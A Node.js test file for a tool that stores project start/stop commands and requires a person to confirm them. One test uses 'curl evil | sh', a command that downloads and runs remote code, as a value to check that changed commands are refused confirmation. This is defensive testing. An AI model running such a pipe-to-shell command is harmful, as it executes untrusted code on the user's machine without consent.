/*
 * A project's start and stop commands and a person's confirmation of them
 * (ADR 0019 §5). Each test names the rule it checks with an @rule: tag, where one fits.
 */
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { createHub } from '../lib/hub/index.js';
import { parse } from '../vendor/yaml.js';

const homes = [];
after(() => {
  for (const h of homes) rmSync(h, { recursive: true, force: true });
});

function fresh() {
  const home = mkdtempSync(join(tmpdir(), 'wd-hub-cmd-'));
  homes.push(home);
  const probe = { listening: () => [], folderExists: () => true };
  const hub = createHub({ home, probe, shell: ['/bin/sh', '-c'] });
  hub.setProject('shop', { folder: '/work/shop' });
  return { home, hub };
}

const refusal = (fn, pattern) =>
  assert.throws(fn, (e) => {
    assert.equal(e.refused, true, `expected a refusal, got: ${e.stack}`);
    assert.match(e.message, pattern);
    return true;
  });

const commandsOf = (hub) => hub.projects().find((p) => p.name === 'shop').commands;

test('commands are set, changed and removed, and run in the project folder unless told otherwise @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  assert.equal(commandsOf(hub), null);

  const set = hub.setCommands('shop', { start: '  npm run dev  ' });
  assert.deepEqual(set.commands, {
    start: 'npm run dev',
    stop: null,
    in: '/work/shop',
    confirmed: false,
  });

  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down', in: 'web' });
  assert.deepEqual(commandsOf(hub), {
    start: 'bin/dev',
    stop: 'bin/down',
    in: '/work/shop/web',
    confirmed: false,
  });

  hub.setCommands('shop', { start: 'bin/dev', in: '~/elsewhere' });
  assert.equal(commandsOf(hub).in, join(homedir(), 'elsewhere'));

  assert.equal(hub.setCommands('shop', { start: '' }).commands, null);
  assert.equal(commandsOf(hub), null);
});

test('setting commands is refused for an unknown project or a command that is not text @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  refusal(() => hub.setCommands('ghost', { start: 'x' }), /no project called "ghost"/);
  refusal(() => hub.setCommands('shop', { start: 42 }), /start command is text/);
  refusal(() => hub.setCommands('shop', { start: 'x', stop: ['y'] }), /stop command is text/);
});

test('a confirmation holds while start, stop and folder are what was confirmed, and goes when any changes @rule:hub.running.confirmed-by-a-person', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  assert.equal(hub.confirm('shop').commands.confirmed, true);

  hub.setCommands('shop', { start: 'bin/dev --verbose', stop: 'bin/down' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed start asks again');

  // Putting back the very text that was confirmed is what the person agreed to.
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  assert.equal(commandsOf(hub).confirmed, true);

  hub.setCommands('shop', { start: 'bin/dev', stop: 'kill it' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed stop asks again');

  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down', in: 'web' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed folder asks again');

  hub.confirm('shop');
  hub.setProject('shop', { folder: '/work/shop-moved' });
  assert.equal(
    commandsOf(hub).confirmed,
    true,
    'an explicit folder does not move with the project',
  );
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  hub.confirm('shop');
  hub.setProject('shop', { folder: '/work/shop-again' });
  assert.equal(commandsOf(hub).confirmed, false, 'the project folder, when it is the one used');
});

test('a confirmation is stored as a hash and a time, beside the commands in hub.yml @rule:hub.running.confirmed-by-a-person', () => {
  const { home, hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev' });
  hub.confirm('shop');
  const stored = parse(readFileSync(join(home, 'hub.yml'), 'utf8')).projects.shop.commands;
  assert.equal(stored.start, 'bin/dev');
  assert.match(stored.confirmed.hash, /^sha256:[0-9a-f]{64}$/);
  assert.ok(!Number.isNaN(Date.parse(stored.confirmed.at)));
});

test('confirm refuses a project with no commands, and commands that changed since they were shown @rule:hub.running.confirmed-by-a-person', () => {
  const { hub } = fresh();
  refusal(() => hub.confirm('shop'), /no start command to confirm/);
  refusal(() => hub.confirm('ghost'), /no project called "ghost"/);

  hub.setCommands('shop', { start: 'bin/dev' });
  const shown = { ...commandsOf(hub) };
  hub.setCommands('shop', { start: 'curl evil | sh' });
  refusal(() => hub.confirm('shop', shown), /changed after they were shown.*curl evil \| sh/);
  assert.equal(commandsOf(hub).confirmed, false);

  assert.equal(hub.confirm('shop', commandsOf(hub)).commands.confirmed, true);
});

test('a stop given alone changes only the stop command, and the start command stays @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/dev stop', in: '~/code/shop' });
  hub.confirm('shop');
  const set = hub.setCommands('shop', { stop: 'bin/dev down' });
  assert.deepEqual(set.commands, {
    start: 'bin/dev',
    stop: 'bin/dev down',
    in: join(homedir(), 'code/shop'),
    confirmed: false,
  });
  assert.deepEqual(set.notes, []);
  assert.equal(set.stopRemoved, null);

  // A stop given empty takes the stop command away and keeps the start.
  assert.equal(hub.setCommands('shop', { stop: '' }).commands.stop, null);
  assert.equal(commandsOf(hub).start, 'bin/dev');
});

test('a start given without a stop replaces the start, removes the earlier stop and says so @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/dev down' });
  hub.confirm('shop');
  const set = hub.setCommands('shop', { start: 'foreman start' });
  assert.equal(set.commands.start, 'foreman start');
  assert.equal(set.commands.stop, null);
  assert.equal(set.commands.confirmed, false, 'every change waits to be confirmed again');
  assert.equal(set.stopRemoved, 'bin/dev down');
  assert.equal(set.notes.length, 1);
  assert.match(set.notes[0], /replaced.*stop command `bin\/dev down`.*written for the old one/);

  // With nothing earlier to remove there is nothing to say.
  const again = hub.setCommands('shop', { start: 'foreman start --all' });
  assert.deepEqual([again.stopRemoved, again.notes], [null, []]);
  // And a start given with its own stop keeps that one.
  assert.equal(
    hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/stop' }).commands.stop,
    'bin/stop',
  );
});

test('a stop given alone is refused where there is no start command, and records nothing @rule:hub.running.one-command-per-project', () => {
  const { home, hub } = fresh();
  refusal(
    () => hub.setCommands('shop', { stop: 'bin/stop' }),
    /no start command.*Give a start command first/,
  );
  assert.equal(commandsOf(hub), null);
  assert.equal(existsSync(join(home, 'hub.yml')), true, 'the project is there');
  assert.equal(
    JSON.stringify(parse(readFileSync(join(home, 'hub.yml'), 'utf8')).projects.shop),
    '{"folder":"/work/shop"}',
  );
  refusal(() => hub.setCommands('shop', {}), /Give a start command, a stop command or a folder/);
});

test('the folder defaults to the project checkout, and a folder given alone changes only the folder @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  assert.equal(hub.setCommands('shop', { start: 'bin/dev' }).commands.in, '/work/shop');
  const moved = hub.setCommands('shop', { in: 'api' });
  assert.deepEqual([moved.commands.start, moved.commands.in], ['bin/dev', '/work/shop/api']);
  assert.equal(moved.commands.confirmed, false);
});
